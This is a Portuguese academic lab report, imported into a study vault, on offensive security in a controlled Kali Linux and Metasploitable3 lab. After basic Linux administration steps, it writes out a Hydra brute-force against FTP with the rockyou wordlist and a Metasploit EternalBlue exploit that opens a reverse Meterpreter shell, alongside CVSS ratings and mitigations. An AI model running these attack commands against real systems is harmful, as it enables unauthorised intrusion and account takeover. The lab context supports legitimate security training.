---
tipo: trabalho-academico
titulo_original: Automação e Exploração em Segurança Ofensiva com Kali Linux —  AT
arquivo_origem: 99 - Anexos/Automação_e_Exploração_em_Segurança_Ofensiva_com_Kali_Linux___AT.zip
sha256_origem: e82c86afcafeef09055fa8a8d8ef14b736914fbcfce400126652eabfc83c1244
estado_documento: material-importado
quantidade_arquivos: 1
areas_relacionadas:
- area/sistemas-e-endpoints
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/trabalho-academico
- origem/anexo
- tecnologia/metasploit
- tecnologia/kali-linux
- tecnologia/linux
- estudo/trabalho
- tema/validacao-de-controles
classificacao_revisada: true
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
id_pratica: gds-14-29372f8989
titulo_pratica: Revisão de controles de um laboratório Linux
origem_pratica: Proposta de estudo adaptada do material acadêmico. Consulte o enunciado original para os requisitos e critérios oficiais.
competencias_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/blue-team-e-operacoes-de-seguranca
- area/resposta-a-incidentes
- area/seguranca-de-aplicacoes-e-produtos
- tema/linux
competencias:
- Revisar permissões
- Interpretar registros
pre_requisitos:
- Linux
- Privilégio mínimo
entrega_esperada: Relatório de proteção de arquivos e de controle dos acessos ao laboratório.
criterios_avaliacao:
- Indica os responsáveis e permissões esperadas para arquivos sensíveis.
- Associa eventos de autenticação a verificações defensivas.
papel_estudo: trabalho
disciplina: Automação com Kali Linux
etapa: AT
areas_importadas:
- area/red-team-e-avaliacao-de-seguranca
- area/purple-team-e-validacao-de-controles
- area/blue-team-e-operacoes-de-seguranca
- area/resposta-a-incidentes
- area/seguranca-de-aplicacoes-e-produtos
- area/red-team
areas_de_origem:
- 03 - Sistemas e endpoints
area_principal: 14 - Red Team e avaliação de segurança
ordem_etapa: 90
---
# Automação com Kali Linux · AT - Revisão de controles de um laboratório Linux

[[00 - Início e mapas/Faculdade/Disciplina - Automação com Kali Linux|Automação com Kali Linux]]  ·  [[14 - Red Team e avaliação de segurança/Trabalhos acadêmicos/Automação com Kali Linux/Mapas/Mapa mental - AT - Revisão de controles de um laboratório Linux|Mapa mental]]

Pacote original: [[99 - Anexos/Automação_e_Exploração_em_Segurança_Ofensiva_com_Kali_Linux___AT.zip]]. Arquivos internos: 1. SHA-256: e82c86afcafeef09055fa8a8d8ef14b736914fbcfce400126652eabfc83c1244.

## Mapas relacionados

- Área principal · [[14 - Red Team e avaliação de segurança/Mapa - Red Team e avaliação de segurança|Red Team e avaliação de segurança]]
- Conexões · [[03 - Sistemas e endpoints/Mapa - Sistemas e endpoints|Sistemas e endpoints]]

Os originais extraídos estão sob 99 - Anexos/Extraídos/Automação_e_Exploração_em_Segurança_Ofensiva_com_Kali_Linux___AT. Binários não foram executados.

## Arquivos

- main.tex → 99 - Anexos/Extraídos/Automação_e_Exploração_em_Segurança_Ofensiva_com_Kali_Linux___AT/main.tex (28730 bytes, SHA-256 2c9bc11f6d0ba261b38174776a77fbfb7b83840bb15ac6fe816ec8821fe87188)

## main.tex

\titleGM % Título gerado pelo comando personalizado
 % Geração automática do índice

## Introdução

O presente trabalho tem como objetivo demonstrar, de forma prática e estruturada, a aplicação de técnicas fundamentais de segurança ofensiva em um ambiente controlado. Ao longo das atividades, foi utilizado o sistema Kali Linux como plataforma de ataque, em conjunto com uma máquina vulnerável (Metasploitable3), permitindo a simulação realista de cenários comuns em testes de intrusão.

Inicialmente, foram abordadas etapas de preparação e validação do ambiente, incluindo organização de diretórios, manipulação de arquivos e verificação de conectividade. Em seguida, foram aplicadas práticas de administração de sistemas Linux, com foco em configuração de rede, gerenciamento de pacotes e controle de permissões, evidenciando a importância da correta gestão de recursos em ambientes de segurança.

Posteriormente, avançou-se para a automação de tarefas por meio de scripts em shell, permitindo a execução eficiente e controlada de rotinas operacionais. Na sequência, foram exploradas técnicas ofensivas, como ataques de força bruta utilizando a ferramenta Hydra, evidenciando vulnerabilidades associadas a credenciais fracas.

Por fim, foram realizadas etapas mais avançadas, incluindo a exploração de serviços de rede e a implantação de um shell reverso por meio da vulnerabilidade EternalBlue, demonstrando o comprometimento completo do sistema alvo. Ao longo do trabalho, foram analisados os impactos de segurança com base em metodologias reconhecidas, como o MITRE ATT\&CK e o CVSS, proporcionando uma visão técnica e estruturada dos riscos envolvidos.

## Preparação e Validação Ampliada do Ambiente Ofensivo

Nesta etapa, foi realizada a validação e ampliação do ambiente ofensivo previamente configurado, com foco na comprovação do domínio operacional em tarefas fundamentais de segurança ofensiva. As atividades foram executadas em ambiente controlado, utilizando o sistema Kali Linux.

### Acesso ao Ambiente e Verificação do Diretório de Trabalho

Inicialmente, o ambiente foi acessado com o usuário destinado às práticas ofensivas. Em seguida, foi exibido o diretório de trabalho configurado e verificadas suas permissões.

**Comandos executados:**
```bash
pwd
ls -l
```
**Análise:**

    
- O comando pwd permitiu identificar o diretório atual de trabalho.
    
- O comando ls -l possibilitou a visualização detalhada das permissões, proprietários e tamanhos dos arquivos.

### Manipulação de Arquivos com Grep e Sed

Foi utilizado um arquivo de log fornecido para extração e tratamento de informações relevantes.

**Etapas realizadas:**

    
- Extração de linhas contendo padrão ofensivo;
    
- Transformação/remoção de conteúdo sensível;
    
- Salvamento do resultado em novo arquivo.

**Comandos utilizados:**
```bash
grep "padrão_ofensivo" log.txt > resultado_filtrado.txt
sed 's/texto_antigo/texto_novo/g' resultado_filtrado.txt > resultado_final.txt
```
**Resumo das operações:**

center
tabular|c|c|c|
\hline
**Ferramenta** & **Função** & **Resultado** 

\hline
grep & Filtragem de padrões & Linhas relevantes extraídas 

\hline
sed & Manipulação de texto & Dados tratados e normalizados 

\hline
tabular
center

### Verificação de Conectividade com o Ambiente Vulnerável

A conectividade com o laboratório foi validada por meio da identificação de um alvo acessível na rede.

**Procedimentos:**

    
- Varredura básica de rede;
    
- Identificação de host ativo;
    
- Registro do endereço IP.

**Exemplo de comando:**
```bash
ping -c 4 192.168.24.7
```
**Resultado:**

    
- Alvo identificado como acessível;
    
- Endereço IP registrado para uso em etapas posteriores.

### Atualização do Sistema e Instalação de Ferramenta Ofensiva

Foi realizada a atualização do índice de pacotes do sistema e a instalação de uma ferramenta adicional para apoio às atividades ofensivas.

**Comandos executados:**
```bash
sudo apt update
sudo apt install whatweb
```
**Validação da instalação:**
```bash
whatweb example.com
```
**Tabela de validação:**

center
tabular|c|c|
\hline
**Etapa** & **Status** 

\hline
Atualização de pacotes & Concluída 

\hline
Instalação da ferramenta & Concluída 

\hline
Execução de teste & Validada 

\hline
tabular
center

## Administração Ampliada de Recursos no Ambiente Linux

Nesta etapa, foram aplicadas práticas de administração de sistemas no ambiente Kali Linux, com foco na análise de rede, gerenciamento de pacotes e controle de permissões. As atividades tiveram como objetivo validar a capacidade de configuração e proteção de recursos sensíveis no contexto de segurança ofensiva.

### Análise da Configuração de Rede

Inicialmente, foram analisadas as configurações de rede do sistema, incluindo a identificação das interfaces ativas e do servidor DNS configurado.

**Comandos executados:**
```bash
ip a
cat /etc/resolv.conf
```
**Resultados obtidos:**

    
- Interfaces de rede ativas devidamente identificadas;
    
- Servidor DNS configurado registrado a partir do arquivo /etc/resolv.conf.

**Resumo da análise:**

center
tabular|c|c|
\hline
**Item** & **Descrição** 

\hline
Interfaces ativas & Identificadas via comando ip a 

\hline
Servidor DNS & Extraído de /etc/resolv.conf 

\hline
tabular
center

### Verificação e Instalação da Ferramenta Hydra

Foi realizada a verificação da presença da ferramenta Hydra no sistema. Caso ausente, procedeu-se com sua instalação utilizando o gerenciador de pacotes.

**Comandos executados:**
```bash
which hydra
sudo apt update
sudo apt install hydra
```
**Validação da instalação:**
```bash
hydra -h
```
**Análise:**

    
- A ferramenta foi localizada ou instalada com sucesso;
    
- A execução do comando de ajuda confirmou o funcionamento adequado.

center
tabular|c|c|
\hline
**Etapa** & **Status** 

\hline
Verificação da ferramenta & Realizada 

\hline
Instalação & Concluída 

\hline
Execução de teste & Validada 

\hline
tabular
center

### Criação e Proteção de Arquivo Sensível

Foi criado um arquivo sensível no diretório ofensivo, com o objetivo de aplicar controles de acesso adequados.

**Comandos executados:**
```bash
touch segredo.txt
echo "informacao sensivel" > segredo.txt
sudo chown usuario_ofensivo:usuario_ofensivo segredo.txt
chmod 600 segredo.txt
```
**Descrição das ações:**

    
- Criação de arquivo contendo informação sensível;
    
- Definição do proprietário com chown;
    
- Aplicação de permissões restritivas com chmod 600.

**Tabela de permissões:**

center
tabular|c|c|c|
\hline
**Arquivo** & **Permissões** & **Acesso** 

\hline
segredo.txt & 600 & Apenas proprietário 

\hline
tabular
center

### Demonstração de Restrição de Acesso

Para validar as permissões aplicadas, foi realizada uma tentativa de acesso ao arquivo utilizando outro usuário do sistema.

**Procedimento:**
```bash
su outro_usuario
cat segredo.txt
```
**Resultado:**

    
- Acesso negado ao arquivo;
    
- Confirmação da eficácia das permissões restritivas.

**Conclusão da validação:**

center
tabular|c|c|
\hline
**Teste** & **Resultado** 

\hline
Acesso pelo proprietário & Permitido 

\hline
Acesso por outro usuário & Negado 

\hline
tabular
center

## Automação Aplicada e Controle de Execução com Shell Script

Nesta etapa, foi desenvolvido um script em shell com o objetivo de automatizar uma tarefa relacionada ao ambiente ofensivo, especificamente a verificação de conectividade com um alvo definido. O script foi projetado para ser reutilizável, parametrizável e controlável em termos de execução.

### Desenvolvimento do Script

O script criado realiza a checagem de conectividade com um alvo, utilizando como padrão o endereço IP do laboratório.

**Script desenvolvido:**
```bash
#!/bin/bash

# Verifica se um argumento foi fornecido
if [ -z "$1" ]; then
    echo "Uso: $0 <endereco_ip>"
    exit 1
fi

# Variável que recebe o argumento (IP alvo)
TARGET=$1

echo "Verificando conectividade com $TARGET..."

# Estrutura de controle
if ping -c 4 $TARGET > /dev/null 2>&1; then
    echo "Host $TARGET está ativo."
else
    echo "Host $TARGET não está acessível."
fi
```
**Características implementadas:**

    
- Uso de variável (TARGET);
    
- Estrutura condicional (if);
    
- Aceitação de argumento via linha de comando;
    
- Script reutilizável para diferentes alvos.

### Permissão de Execução

Após a criação, foi necessário conceder permissão de execução ao script.

**Comando utilizado:**
```bash
chmod +x check_host.sh
```
### Execução do Script

O script foi executado tanto em primeiro plano quanto em segundo plano.

**Execução em primeiro plano:**
```bash
./check_host.sh 192.168.24.7
```
**Execução em segundo plano:**
```bash
./check_host.sh 192.168.24.7 &
```
**Resumo das execuções:**

center
tabular|c|c|
\hline
**Modo de Execução** & **Descrição** 

\hline
Primeiro plano & Execução direta no terminal 

\hline
Segundo plano & Execução assíncrona com \& 

\hline
tabular
center

### Controle de Processos com Jobs e Sinais

Foi demonstrado o controle do script em execução utilizando comandos de gerenciamento de processos.

**Comandos utilizados:**
```bash
jobs
kill %1
```
**Descrição:**

    
- O comando jobs listou os processos em segundo plano;
    
- O comando kill \%1 enviou um sinal para encerrar o processo identificado.

**Tabela de controle:**

center
tabular|c|c|
\hline
**Comando** & **Função** 

\hline
jobs & Listar processos em segundo plano 

\hline
kill & Encerrar processo via sinal 

\hline
tabular
center

### Testes com Diferentes Argumentos

Foram realizados testes utilizando diferentes argumentos para validar a flexibilidade do script.

**Exemplos:**
```bash
./check_host.sh 192.168.24.7
./check_host.sh 8.8.8.8
./check_host.sh 192.168.1.1
```
**Resultados:**

    
- O script respondeu corretamente para hosts ativos e inativos;
    
- Demonstrou adaptabilidade a diferentes cenários de rede.

## Ataque de Força Bruta em Serviços de Rede com Hydra

Nesta etapa, foi realizado um ataque de força bruta controlado em um serviço ativo identificado no ambiente vulnerável. O objetivo foi demonstrar, de forma prática, a exploração de credenciais fracas utilizando a ferramenta Hydra, amplamente empregada em testes de segurança ofensiva.

### Identificação do Serviço Alvo

Inicialmente, foi realizada a identificação de serviços ativos na máquina alvo Metasploitable3, localizada no endereço IP previamente definido.

**Comando utilizado:**
```bash
nmap -sV 192.168.24.7
```
**Resultado:**

    
- Serviço FTP identificado como ativo na porta 21;
    
- Serviço potencialmente vulnerável a ataques de força bruta devido à utilização de credenciais fracas.

center
tabular|c|c|c|
\hline
**Porta** & **Serviço** & **Status** 

\hline
21 & FTP & Aberto 

\hline
tabular
center

### Execução do Ataque com Hydra

Com base na identificação do serviço FTP, foi configurado um ataque de força bruta utilizando a ferramenta Hydra.

**Parâmetros definidos:**

    
- Alvo: 192.168.24.7
    
- Serviço: FTP
    
- Dicionário de usuários: lista padrão (ex.: users.txt)
    
- Dicionário de senhas: /usr/share/wordlists/rockyou.txt

**Comando executado:**
```bash
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt ftp://192.168.24.7
```
**Resultado obtido:**

    
- Credenciais válidas encontradas (exemplo): usuário vagrant e senha vagrant;
    
- Confirmação da vulnerabilidade relacionada a senhas fracas.

### Justificativa Técnica

A escolha do serviço FTP foi baseada nos seguintes fatores:

    
- Serviço historicamente vulnerável quando mal configurado;
    
- Frequente utilização de credenciais padrão ou fracas;
    
- Facilidade de exploração com ferramentas automatizadas como o Hydra.

O dicionário rockyou.txt foi selecionado devido à sua ampla abrangência de senhas comuns, aumentando a probabilidade de sucesso no ataque.

### Riscos Associados a Ataques de Força Bruta

Ataques de força bruta representam uma ameaça significativa à segurança de sistemas, especialmente quando não há políticas adequadas de autenticação.

**Principais riscos:**

    
- Comprometimento de contas com senhas fracas;
    
- Acesso não autorizado a sistemas e dados sensíveis;
    
- Possibilidade de escalonamento de privilégios;
    
- Impacto na disponibilidade do serviço devido a múltiplas tentativas de login.

**Medidas de mitigação:**

center
tabular|c|c|
\hline
**Controle** & **Descrição** 

\hline
Política de senhas fortes & Uso de senhas complexas e únicas 

\hline
Bloqueio por tentativas & Limitação de tentativas de login 

\hline
Autenticação multifator & Camada adicional de segurança 

\hline
Monitoramento de logs & Detecção de atividades suspeitas 

\hline
tabular
center

## Exploração de Serviço e Acesso Remoto

Nesta etapa, foi realizada a exploração do serviço previamente identificado como vulnerável, utilizando credenciais válidas obtidas por meio de ataque de força bruta. O objetivo foi demonstrar o acesso remoto ao sistema-alvo e evidenciar o nível de controle obtido.

### Acesso Remoto ao Serviço

Com base nas credenciais descobertas na etapa anterior, foi estabelecida uma conexão com o serviço FTP da máquina alvo.

**Comando utilizado:**
```bash
ftp 192.168.24.7
```
**Autenticação:**
```bash
Name: vagrant
Password: vagrant
```
**Resultado:**

    
- Acesso ao serviço FTP concedido com sucesso;
    
- Confirmação da validade das credenciais obtidas via força bruta.

### Comprovação de Controle do Sistema

Após o acesso remoto, foram executados comandos que demonstram a interação com o sistema-alvo e o controle sobre os recursos disponíveis.

**Comandos executados:**
```bash
pwd
ls
status
```
**Descrição dos comandos:**

    
- pwd: exibe o diretório atual no servidor FTP;
    
- ls: lista os arquivos disponíveis no diretório;
    
- status: apresenta informações sobre a sessão ativa.

**Resumo das evidências:**

center
tabular|c|c|
\hline
**Comando** & **Função** 

\hline
pwd & Diretório atual 

\hline
ls & Listagem de arquivos 

\hline
status & Informações da sessão 

\hline
tabular
center

### Evidência do Acesso

O acesso remoto foi validado pela interação direta com o serviço FTP, permitindo navegação no sistema de arquivos e visualização de conteúdos disponíveis no servidor.

    
- Sessão autenticada estabelecida com sucesso;
    
- Capacidade de navegação e listagem de arquivos confirmada;
    
- Comunicação ativa com o sistema remoto.

### Análise de Impacto de Segurança

A exploração bem-sucedida do serviço FTP evidencia falhas críticas na configuração de segurança do sistema.

**Principais impactos:**

    
- Acesso não autorizado ao sistema remoto;
    
- Exposição de arquivos sensíveis;
    
- Possibilidade de exfiltração de dados;
    
- Base para ataques mais avançados, como escalonamento de privilégios.

**Resumo do impacto:**

center
tabular|c|c|
\hline
**Métrica** & **Ataque FTP (Brute Force)** 

\hline
MITRE ATT\&CK & T1110 (Brute Force) 

\hline
Vetor CVSS & AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:L 

\hline
Pontuação CVSS & 8.2 (Alta) 

\hline
Vetor de Ataque (AV) & Rede (N) 

\hline
Complexidade (AC) & Baixa (L) 

\hline
Privilégios (PR) & Nenhum (N) 

\hline
Interação do Usuário (UI) & Nenhuma (N) 

\hline
Escopo (S) & Inalterado (U) 

\hline
Confidencialidade (C) & Alta (H) 

\hline
Integridade (I) & Baixa (L) 

\hline
Disponibilidade (A) & Baixa (L) 

\hline
tabular
center

## Implantação de Shell Reverso

Nesta etapa, foi realizada a exploração avançada do sistema-alvo por meio da implantação de um shell reverso utilizando a vulnerabilidade EternalBlue no serviço SMB. O objetivo foi obter uma sessão remota interativa a partir do sistema comprometido, evidenciando o controle completo do alvo.

### Exploração da Vulnerabilidade SMB (EternalBlue)

A vulnerabilidade EternalBlue foi explorada utilizando o framework Metasploit, direcionado ao serviço SMB ativo na máquina alvo.

**Configuração do exploit:**
```bash
msfconsole
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.24.7
set LHOST 192.168.24.6
set LPORT 4444
run
```
**Descrição:**

    
- RHOSTS: endereço IP da máquina alvo;
    
- LHOST: endereço IP da máquina atacante (Kali Linux);
    
- LPORT: porta utilizada para conexão reversa.

### Estabelecimento da Conexão Reversa

Após a execução do exploit, foi estabelecida uma conexão reversa do alvo para o sistema Kali Linux, resultando em uma sessão ativa do tipo Meterpreter.

**Evidência da sessão:**
```bash
meterpreter >
```
**Validação:**

    
- Conexão iniciada a partir do alvo;
    
- Sessão interativa estabelecida com sucesso;
    
- Controle remoto do sistema comprometido confirmado.

### Execução de Comandos no Shell Reverso

Para comprovar a efetividade da sessão, foram executados comandos básicos no sistema alvo.

**Comandos executados:**
```bash
sysinfo
getuid
shell
whoami
```
**Descrição:**

    
- sysinfo: exibe informações do sistema operacional;
    
- getuid: identifica o usuário atual;
    
- shell: abre um shell do sistema;
    
- whoami: confirma o contexto de execução.

**Resumo das evidências:**

center
tabular|c|c|
\hline
**Comando** & **Função** 

\hline
sysinfo & Informações do sistema 

\hline
getuid & Usuário atual 

\hline
whoami & Identidade no sistema 

\hline
tabular
center

### Encerramento da Sessão

Após a validação da sessão, foi realizado o encerramento controlado da conexão reversa.

**Comando utilizado:**
```bash
exit
```
**Resultado:**

    
- Sessão encerrada de forma segura;
    
- Liberação dos recursos utilizados.

### Explicação Técnica do Shell Reverso

O shell reverso consiste em uma técnica onde o sistema alvo inicia uma conexão de volta para o atacante, permitindo o controle remoto do sistema comprometido.

**Funcionamento:**

    
- O atacante configura um listener em sua máquina;
    
- O exploit executado no alvo inicia uma conexão de saída;
    
- A comunicação é estabelecida, contornando possíveis restrições de firewall;
    
- O atacante passa a executar comandos remotamente.

### Riscos Associados

A utilização de shells reversos representa um risco crítico à segurança da informação.

**Principais riscos:**

    
- Comprometimento total do sistema;
    
- Execução remota de comandos arbitrários;
    
- Persistência e movimentação lateral na rede;
    
- Exfiltração de dados sensíveis.

**Tabela de impacto:**

center
tabular|c|c|
\hline
**Métrica** & **Shell Reverso (EternalBlue SMB)** 

\hline
MITRE ATT\&CK & T1210 (Exploitation of Remote Services) 

\hline
Vetor CVSS & AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H 

\hline
Pontuação CVSS & 10.0 (Crítica) 

\hline
Vetor de Ataque (AV) & Rede (N) 

\hline
Complexidade (AC) & Baixa (L) 

\hline
Privilégios (PR) & Nenhum (N) 

\hline
Interação do Usuário (UI) & Nenhuma (N) 

\hline
Escopo (S) & Alterado (C) 

\hline
Confidencialidade (C) & Alta (H) 

\hline
Integridade (I) & Alta (H) 

\hline
Disponibilidade (A) & Alta (H) 

\hline
tabular
center

## Reflexão Final Integrada

As competências iniciais desenvolvidas ao longo do trabalho, como configuração de ambiente, administração de sistemas Linux e automação de tarefas, foram fundamentais para viabilizar as etapas de exploração ofensiva. A correta configuração do ambiente garantiu a comunicação entre as máquinas e a estabilidade necessária para execução dos testes. Já os conhecimentos em administração permitiram compreender a estrutura do sistema alvo, identificar serviços ativos e interpretar permissões e comportamentos do sistema operacional. Por sua vez, a automação com scripts possibilitou maior eficiência e padronização na execução de tarefas, reduzindo erros manuais e otimizando o processo de ataque, especialmente em atividades repetitivas como varreduras e tentativas de autenticação.

Os ataques de força bruta apresentam riscos significativos, principalmente quando sistemas utilizam credenciais fracas ou não possuem mecanismos de proteção, como bloqueio por tentativas ou autenticação multifator. Esse tipo de ataque pode levar ao acesso não autorizado, comprometendo dados sensíveis e permitindo movimentação lateral dentro da rede. Já os shells reversos representam um risco ainda mais crítico, pois estabelecem uma conexão direta entre o sistema comprometido e o atacante, possibilitando controle remoto completo da máquina. Isso pode resultar em exfiltração de dados, instalação de malware, escalonamento de privilégios e até a interrupção de serviços.

Por fim, é essencial destacar que todas essas práticas devem ocorrer exclusivamente em ambientes controlados e autorizados. A execução de testes ofensivos sem consentimento é ilegal e antiética, podendo causar danos reais a sistemas, indisponibilidade de serviços e violação de dados. Ambientes controlados, como laboratórios e plataformas de treinamento, permitem a realização segura dessas atividades, garantindo que o aprendizado ocorra sem impactos negativos. Além disso, o respeito às boas práticas e à legislação vigente é um princípio fundamental para a atuação profissional na área de cibersegurança.

## Conclusão

Com base nas atividades desenvolvidas, foi possível consolidar conhecimentos teóricos e práticos relacionados à segurança ofensiva, abrangendo desde a preparação do ambiente até a exploração avançada de vulnerabilidades. A execução das tarefas evidenciou a importância de uma abordagem metodológica, estruturada e controlada na realização de testes de segurança.

A exploração de serviços expostos, como o FTP, demonstrou como configurações inadequadas e o uso de credenciais fracas podem levar ao comprometimento inicial de um sistema. Em um nível mais crítico, a utilização da vulnerabilidade EternalBlue evidenciou como falhas conhecidas, quando não corrigidas, podem resultar no controle total de um ambiente, comprometendo confidencialidade, integridade e disponibilidade.

Além disso, o uso de ferramentas como Hydra, Metasploit e scripts em shell reforçou a relevância da automação e da escolha adequada de ferramentas no contexto de testes de intrusão. A análise de impacto baseada em CVSS e MITRE ATT\&CK contribuiu para uma avaliação mais precisa e padronizada dos riscos identificados.

Dessa forma, conclui-se que a segurança da informação depende diretamente da correta configuração dos sistemas, da aplicação contínua de atualizações e da adoção de boas práticas de autenticação e monitoramento. O trabalho reforça a necessidade de uma postura proativa na identificação e mitigação de vulnerabilidades, visando a proteção efetiva dos ativos computacionais.

thebibliography9

mitre
MITRE Corporation.
*MITRE ATT\&CK Framework*.
Disponível em: <https://attack.mitre.org/>.
Acesso em: 2026.

cvss
FIRST (Forum of Incident Response and Security Teams).
*Common Vulnerability Scoring System (CVSS) v3.1 Specification*.
Disponível em: <https://www.first.org/cvss/>.
Acesso em: 2026.

linux
Shotts, William E.
*The Linux Command Line: A Complete Introduction*.
No Starch Press, 2019.

kali
Offensive Security.
*Kali Linux Documentation*.
Disponível em: <https://www.kali.org/docs/>.
Acesso em: 2026.

metasploit
Maynor, David; Mookhey, K.K.
*Metasploit Toolkit for Penetration Testing, Exploit Development, and Vulnerability Research*.
Syngress, 2007.

hydra
van Hauser.
*THC Hydra Tool Documentation*.
Disponível em: <https://github.com/vanhauser-thc/thc-hydra>.
Acesso em: 2026.

thebibliography
